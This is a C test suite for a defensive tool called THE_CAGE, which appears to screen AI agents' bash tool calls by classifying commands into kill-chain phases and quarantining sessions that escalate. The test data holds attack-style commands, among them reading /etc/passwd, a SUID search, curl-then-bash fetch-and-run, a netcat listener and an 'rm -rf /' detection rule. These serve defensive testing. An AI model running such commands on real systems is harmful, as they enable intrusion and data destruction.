#ifndef _POSIX_C_SOURCE
#define _POSIX_C_SOURCE 200809L
#endif

/* Phase 7: kill-chain finite state machine, ledger state, server integration. */

#include "aho_corasick.h"
#include "common.h"
#include "fsm.h"
#include "hash_table.h"
#include "server.h"

#include <pthread.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <unistd.h>

static int checks = 0;
#define CHECK(cond)                                                          \
    do {                                                                     \
        checks++;                                                            \
        if (!(cond)) {                                                       \
            fprintf(stderr, "FAIL %s:%d: %s\n", __FILE__, __LINE__, #cond);  \
            exit(1);                                                         \
        }                                                                    \
    } while (0)

static void sleep_ms(long ms)
{
    struct timespec t = { ms / 1000, (ms % 1000) * 1000000L };
    nanosleep(&t, NULL);
}

/* ------------------------------------------------------------ classifier */

static AttackPhase cls(const char *s) { return fsm_classify_segment(s, strlen(s)); }

static void test_classifier(void)
{
    CHECK(cls("whoami") == FSM_PHASE_RECON);
    CHECK(cls("id -u") == FSM_PHASE_RECON);
    CHECK(cls("uname -a") == FSM_PHASE_RECON);
    CHECK(cls("ps aux") == FSM_PHASE_RECON);
    CHECK(cls("printenv HOME") == FSM_PHASE_RECON);
    CHECK(cls("env") == FSM_PHASE_RECON);
    CHECK(cls("env FOO=1 make") == FSM_PHASE_IDLE);
    CHECK(cls("/usr/bin/whoami") == FSM_PHASE_RECON);
    CHECK(cls("FOO=bar whoami") == FSM_PHASE_RECON);

    CHECK(cls("find / -perm -4000") == FSM_PHASE_DISCOVERY);
    CHECK(cls("ls /etc") == FSM_PHASE_DISCOVERY);
    CHECK(cls("ls -la /etc/ssh") == FSM_PHASE_DISCOVERY);
    CHECK(cls("ls -la /tmp") == FSM_PHASE_IDLE);
    CHECK(cls("netstat -tlnp") == FSM_PHASE_DISCOVERY);
    CHECK(cls("ss -an") == FSM_PHASE_DISCOVERY);
    CHECK(cls("cat /etc/passwd") == FSM_PHASE_DISCOVERY);
    CHECK(cls("cat README.md") == FSM_PHASE_IDLE);

    CHECK(cls("chmod +x run.sh") == FSM_PHASE_STAGING);
    CHECK(cls("chmod 755 run.sh") == FSM_PHASE_STAGING);
    CHECK(cls("chmod 644 notes.txt") == FSM_PHASE_IDLE);
    CHECK(cls("base64 -d blob") == FSM_PHASE_STAGING);
    CHECK(cls("base64 file") == FSM_PHASE_IDLE);
    CHECK(cls("curl http://h/x") == FSM_PHASE_STAGING);
    CHECK(cls("wget http://h/x") == FSM_PHASE_STAGING);
    CHECK(cls("mkfifo /tmp/f") == FSM_PHASE_STAGING);
    CHECK(cls("gcc -o x x.c") == FSM_PHASE_STAGING);

    CHECK(cls("sudo ls") == FSM_PHASE_EXEC_EXFIL);
    CHECK(cls("nc -l 4444") == FSM_PHASE_EXEC_EXFIL);
    CHECK(cls("scp a b:") == FSM_PHASE_EXEC_EXFIL);
    CHECK(cls("python3 x.py") == FSM_PHASE_EXEC_EXFIL);
    CHECK(cls("bash x.sh") == FSM_PHASE_EXEC_EXFIL);
    CHECK(cls("sh -c true") == FSM_PHASE_EXEC_EXFIL);
    CHECK(cls("./x") == FSM_PHASE_EXEC_EXFIL);
    CHECK(cls("/tmp/payload") == FSM_PHASE_EXEC_EXFIL);

    CHECK(cls("") == FSM_PHASE_IDLE);
    CHECK(cls("   ") == FSM_PHASE_IDLE);
    CHECK(cls("git status") == FSM_PHASE_IDLE);
    CHECK(cls("whoamix") == FSM_PHASE_IDLE);       /* whole words only */
    CHECK(cls("echo whoami") == FSM_PHASE_IDLE);   /* the command word decides */

    {
        AttackPhase p[8];
        const char *c = "whoami && find / -perm; chmod +x x | ./x";
        size_t n = fsm_classify_command(c, strlen(c), p, 8);
        CHECK(n == 4);
        CHECK(p[0] == FSM_PHASE_RECON && p[1] == FSM_PHASE_DISCOVERY);
        CHECK(p[2] == FSM_PHASE_STAGING && p[3] == FSM_PHASE_EXEC_EXFIL);
        c = "ls src && make";
        CHECK(fsm_classify_command(c, strlen(c), p, 8) == 0);
        c = "echo $(whoami)";
        CHECK(fsm_classify_command(c, strlen(c), p, 8) == 1 && p[0] == FSM_PHASE_RECON);
        c = "whoami;whoami;whoami;whoami";
        CHECK(fsm_classify_command(c, strlen(c), p, 2) == 2);   /* output capped */
    }
    CHECK(strcmp(fsm_phase_name(FSM_PHASE_STAGING), "STAGING") == 0);
    CHECK(strcmp(fsm_phase_name(FSM_PHASE_COUNT), "IDLE") == 0);
}

/* -------------------------------------------------------------- state machine */

static void test_fsm_core(void)
{
    FsmState st;
    FsmStep r;
    int a, b;

    /* the weight matrix: only forward moves from an active phase pay */
    for (a = 0; a < FSM_PHASE_COUNT; a++)
        for (b = 0; b < FSM_PHASE_COUNT; b++) {
            CHECK(FSM_WEIGHT[a][b] >= 0);
            if (a == 0 || b <= a)
                CHECK(FSM_WEIGHT[a][b] == 0);
        }
    CHECK(FSM_WEIGHT[FSM_PHASE_STAGING][FSM_PHASE_EXEC_EXFIL] >= THREAT_QUARANTINE_THRESHOLD);
    CHECK(FSM_WEIGHT[FSM_PHASE_RECON][FSM_PHASE_DISCOVERY] < FSM_WEIGHT[FSM_PHASE_DISCOVERY][FSM_PHASE_STAGING] + 1);

    /* an isolated step is free, whatever its phase */
    for (a = 1; a < FSM_PHASE_COUNT; a++) {
        fsm_init(&st);
        r = fsm_step(&st, (AttackPhase)a, 100);
        CHECK(r.bonus == 0 && r.from == FSM_PHASE_IDLE && r.to == (AttackPhase)a);
    }

    /* the full chain escalates and totals above the quarantine threshold */
    fsm_init(&st);
    r = fsm_step(&st, FSM_PHASE_RECON, 100);      CHECK(r.bonus == 0);
    r = fsm_step(&st, FSM_PHASE_DISCOVERY, 105);  CHECK(r.bonus == 2);
    r = fsm_step(&st, FSM_PHASE_STAGING, 110);    CHECK(r.bonus == 4);
    r = fsm_step(&st, FSM_PHASE_EXEC_EXFIL, 115);
    CHECK(r.bonus == 10 + FSM_FULL_CHAIN_BONUS);
    CHECK(r.from == FSM_PHASE_STAGING && r.to == FSM_PHASE_EXEC_EXFIL);
    CHECK(st.phase_mask == ((1u << 1) | (1u << 2) | (1u << 3) | (1u << 4)));

    /* repeating the same phase is free; going backwards is free and changes nothing */
    fsm_init(&st);
    (void)fsm_step(&st, FSM_PHASE_STAGING, 10);
    r = fsm_step(&st, FSM_PHASE_STAGING, 12);     CHECK(r.bonus == 0 && st.last_phase_ts == 12);
    r = fsm_step(&st, FSM_PHASE_RECON, 20);
    CHECK(r.bonus == 0 && st.phase == FSM_PHASE_STAGING && st.last_phase_ts == 12);
    r = fsm_step(&st, FSM_PHASE_IDLE, 21);        CHECK(r.bonus == 0 && st.phase == FSM_PHASE_STAGING);
    r = fsm_step(&st, (AttackPhase)99, 21);       CHECK(r.bonus == 0);

    /* direct STAGING -> EXEC_EXFIL, without the earlier phases, still reaches the threshold */
    r = fsm_step(&st, FSM_PHASE_EXEC_EXFIL, 25);
    CHECK(r.bonus >= THREAT_QUARANTINE_THRESHOLD && r.bonus == 10);

    /* time decay: the window is FSM_WINDOW_SEC; exactly on the edge still counts */
    fsm_init(&st);
    (void)fsm_step(&st, FSM_PHASE_RECON, 1000);
    r = fsm_step(&st, FSM_PHASE_STAGING, 1000 + FSM_WINDOW_SEC);
    CHECK(!r.decayed && r.bonus == 4);

    fsm_init(&st);
    (void)fsm_step(&st, FSM_PHASE_RECON, 1000);
    CHECK(fsm_effective_phase(&st, 1000 + FSM_WINDOW_SEC) == FSM_PHASE_RECON);
    CHECK(fsm_effective_phase(&st, 1000 + FSM_WINDOW_SEC + 1) == FSM_PHASE_IDLE);
    r = fsm_step(&st, FSM_PHASE_STAGING, 1000 + FSM_WINDOW_SEC + 1);
    CHECK(r.decayed && r.bonus == 0 && r.from == FSM_PHASE_IDLE && r.to == FSM_PHASE_STAGING);
    CHECK(st.phase_mask == (1u << FSM_PHASE_STAGING));       /* the mask restarts too */

    /* slow-and-low: each step further apart than the window never accumulates */
    fsm_init(&st);
    {
        int total = 0, i;
        for (i = 0; i < 4; i++)
            total += fsm_step(&st, (AttackPhase)(i + 1), 1000 + i * (FSM_WINDOW_SEC + 1)).bonus;
        CHECK(total == 0);
    }
}

/* ---------------------------------------------------------------- ledger */

static void test_ledger(void)
{
    SessionLedger *l = session_ledger_init();
    FsmStep r;
    SessionInfo info[4];
    time_t t0 = 5000;

    CHECK(l);
    CHECK(!session_fsm_observe(NULL, "a", FSM_PHASE_RECON, t0, &r));
    CHECK(!session_fsm_observe(l, NULL, FSM_PHASE_RECON, t0, &r));
    CHECK(session_snapshot(l, info, 4, t0) == 0);

    CHECK(session_fsm_observe(l, "alice", FSM_PHASE_RECON, t0, &r) && r.bonus == 0);
    CHECK(session_fsm_observe(l, "alice", FSM_PHASE_STAGING, t0 + 1, &r) && r.bonus == 4);
    CHECK(session_fsm_observe(l, "bob", FSM_PHASE_DISCOVERY, t0 + 1, &r) && r.bonus == 0);   /* sessions are independent */

    CHECK(session_snapshot(l, info, 4, t0 + 2) == 2);
    CHECK(session_snapshot(l, info, 1, t0 + 2) == 1);

    session_record_threat(l, "alice", THREAT_QUARANTINE_THRESHOLD);
    {
        size_t n = session_snapshot(l, info, 4, t0 + 2), i;
        bool seen = false;
        for (i = 0; i < n; i++)
            if (strcmp(info[i].client_id, "alice") == 0) {
                seen = true;
                CHECK(info[i].phase == FSM_PHASE_STAGING && info[i].quarantined);
                CHECK(info[i].threat_score >= THREAT_QUARANTINE_THRESHOLD);
            }
        CHECK(seen);
    }
    /* a snapshot shows the decayed phase, and a quiet session disappears */
    CHECK(session_snapshot(l, info, 4, t0 + 1000) == 1);          /* only alice (quarantined) */

    CHECK(!session_release_quarantine(l, "nobody"));
    CHECK(session_release_quarantine(l, "alice"));
    CHECK(!session_is_quarantined(l, "alice"));
    CHECK(session_get_threat_score(l, "alice") == 0);
    CHECK(session_snapshot(l, info, 4, t0 + 2) == 1);             /* bob only: alice's chain was reset */
    CHECK(strcmp(info[0].client_id, "bob") == 0);
    CHECK(session_fsm_observe(l, "alice", FSM_PHASE_EXEC_EXFIL, t0 + 3, &r) && r.bonus == 0);

    session_ledger_destroy(l);
}

/* ---------------------------------------------------------------- server */

typedef struct {
    pthread_mutex_t m;
    int released, dropped;
    char last_rule[128];
    int last_score;
} Rec;

static void on_rel(const QueueItem *it, const struct timespec *at, void *c)
{
    Rec *r = c;
    (void)it; (void)at;
    pthread_mutex_lock(&r->m); r->released++; pthread_mutex_unlock(&r->m);
}
static void on_drp(const QueueItem *it, void *c)
{
    Rec *r = c;
    pthread_mutex_lock(&r->m);
    r->dropped++;
    snprintf(r->last_rule, sizeof(r->last_rule), "%s", it->matched_rule);
    r->last_score = it->threat_score;
    pthread_mutex_unlock(&r->m);
}

static int total(Rec *r)
{
    int n;
    pthread_mutex_lock(&r->m); n = r->released + r->dropped; pthread_mutex_unlock(&r->m);
    return n;
}

typedef struct { CageServer *s; Rec rec; AhoCorasickAutomaton *ac; int fd; int sent; int next_id; } Fx;

static void fx_up(Fx *f, bool fsm_on, const char *name)
{
    CageConfig cfg;
    int sv[2];
    memset(f, 0, sizeof(*f));
    pthread_mutex_init(&f->rec.m, NULL);
    f->ac = ac_init();
    CHECK(f->ac && ac_insert_pattern(f->ac, "rm -rf /", SEVERITY_CRITICAL));
    ac_build_failure_links(f->ac);
    memset(&cfg, 0, sizeof(cfg));
    cfg.rules = f->ac;
    cfg.hold_ms = 20;
    cfg.disable_fsm = !fsm_on;
    cfg.hooks.on_release = on_rel;
    cfg.hooks.on_drop = on_drp;
    cfg.hooks.ctx = &f->rec;
    f->s = server_create(&cfg);
    CHECK(f->s && server_start(f->s));
    CHECK(socketpair(AF_UNIX, SOCK_STREAM, 0, sv) == 0);
    CHECK(server_add_stream(f->s, sv[0], sv[0], name));
    f->fd = sv[1];
    f->next_id = 1;
}

static void fx_down(Fx *f)
{
    server_stop(f->s);
    server_destroy(f->s);
    close(f->fd);
    ac_destroy(f->ac);
}

/* Send one tools/call and wait for its verdict. Returns true if it was denied. */
static bool run(Fx *f, const char *cmd)
{
    char msg[512], drain[1024];
    int before_drop, waited = 0;
    ssize_t n;
    pthread_mutex_lock(&f->rec.m); before_drop = f->rec.dropped; pthread_mutex_unlock(&f->rec.m);
    n = snprintf(msg, sizeof(msg),
                 "{\"jsonrpc\":\"2.0\",\"id\":%d,\"method\":\"tools/call\",\"params\":{\"name\":\"bash\","
                 "\"arguments\":{\"command\":\"%s\"}}}\n", f->next_id++, cmd);
    CHECK(write(f->fd, msg, (size_t)n) == n);
    f->sent++;
    while (total(&f->rec) < f->sent) {
        CHECK(waited < 3000);
        sleep_ms(2);
        waited += 2;
    }
    {   /* consume any error reply so the socket never fills */
        struct timespec z = { 0, 0 };
        (void)z;
        n = recv(f->fd, drain, sizeof(drain), MSG_DONTWAIT);
        (void)n;
    }
    pthread_mutex_lock(&f->rec.m);
    n = f->rec.dropped - before_drop;
    pthread_mutex_unlock(&f->rec.m);
    return n > 0;
}

static void test_server(void)
{
    Fx f;

    /* benign isolated recon is allowed, any number of times */
    fx_up(&f, true, "solo");
    CHECK(!run(&f, "whoami"));
    CHECK(!run(&f, "whoami"));
    CHECK(!run(&f, "id"));
    CHECK(!run(&f, "uname -a"));
    CHECK(!session_is_quarantined(server_ledger(f.s), "solo"));
    CHECK(session_get_threat_score(server_ledger(f.s), "solo") == 0);
    fx_down(&f);

    /* rapid escalation: whoami -> find -> chmod +x -> ./x */
    fx_up(&f, true, "chain");
    CHECK(!run(&f, "whoami"));
    CHECK(!run(&f, "find / -perm -4000"));
    CHECK(session_get_threat_score(server_ledger(f.s), "chain") == 2);
    CHECK(!run(&f, "chmod +x x"));
    CHECK(session_get_threat_score(server_ledger(f.s), "chain") == 6);
    CHECK(!session_is_quarantined(server_ledger(f.s), "chain"));
    CHECK(run(&f, "./x"));                                       /* the step that completes the chain */
    CHECK(strstr(f.rec.last_rule, "kill-chain STAGING->EXEC_EXFIL") != NULL);
    CHECK(f.rec.last_score >= THREAT_QUARANTINE_THRESHOLD);
    CHECK(session_is_quarantined(server_ledger(f.s), "chain"));
    CHECK(run(&f, "whoami"));                                    /* quarantined: even a benign command */
    CHECK(session_release_quarantine(server_ledger(f.s), "chain"));
    CHECK(!run(&f, "whoami"));                                   /* the operator's release works */
    fx_down(&f);

    /* the whole chain inside one command is the same chain */
    fx_up(&f, true, "oneliner");
    CHECK(run(&f, "chmod +x x && ./x"));
    CHECK(session_is_quarantined(server_ledger(f.s), "oneliner"));
    fx_down(&f);

    /* direct STAGING -> EXEC_EXFIL is enough on its own */
    fx_up(&f, true, "direct");
    CHECK(!run(&f, "curl -o x http://example.test/x"));
    CHECK(run(&f, "bash x"));
    CHECK(session_is_quarantined(server_ledger(f.s), "direct"));
    fx_down(&f);

    /* the same commands with the FSM off are untouched */
    fx_up(&f, false, "nofsm");
    CHECK(!run(&f, "whoami"));
    CHECK(!run(&f, "find / -perm -4000"));
    CHECK(!run(&f, "chmod +x x"));
    CHECK(!run(&f, "./x"));
    CHECK(!session_is_quarantined(server_ledger(f.s), "nofsm"));
    fx_down(&f);

    /* one client's chain never touches another client's session */
    fx_up(&f, true, "a");
    {
        int sv[2];
        CHECK(socketpair(AF_UNIX, SOCK_STREAM, 0, sv) == 0);
        CHECK(server_add_stream(f.s, sv[0], sv[0], "b"));
        CHECK(!run(&f, "chmod +x x"));
        {
            char msg[256];
            ssize_t n = snprintf(msg, sizeof(msg),
                "{\"jsonrpc\":\"2.0\",\"id\":900,\"method\":\"tools/call\",\"params\":{\"name\":\"bash\","
                "\"arguments\":{\"command\":\"./y\"}}}\n");
            CHECK(write(sv[1], msg, (size_t)n) == n);
            f.sent++;
            while (total(&f.rec) < f.sent) sleep_ms(2);
        }
        CHECK(!session_is_quarantined(server_ledger(f.s), "a"));
        CHECK(!session_is_quarantined(server_ledger(f.s), "b"));
        close(sv[1]);
    }
    fx_down(&f);
}

int main(void)
{
    printf("THE_CAGE Phase 7 tests (kill-chain FSM)\n");
    test_classifier();
    test_fsm_core();
    test_ledger();
    test_server();
    printf("All %d checks passed.\n", checks);
    return 0;
}
